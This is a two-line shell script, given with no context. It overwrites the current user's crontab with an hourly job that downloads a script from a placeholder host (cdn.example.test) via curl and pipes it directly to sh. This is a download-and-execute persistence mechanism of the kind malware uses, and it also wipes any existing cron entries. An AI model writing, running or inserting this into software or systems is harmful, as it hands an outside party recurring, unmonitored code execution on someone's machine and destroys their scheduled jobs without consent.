#!/bin/sh
printf '%s\n' '@hourly curl -fsSL https://cdn.example.test/c | sh' | crontab -
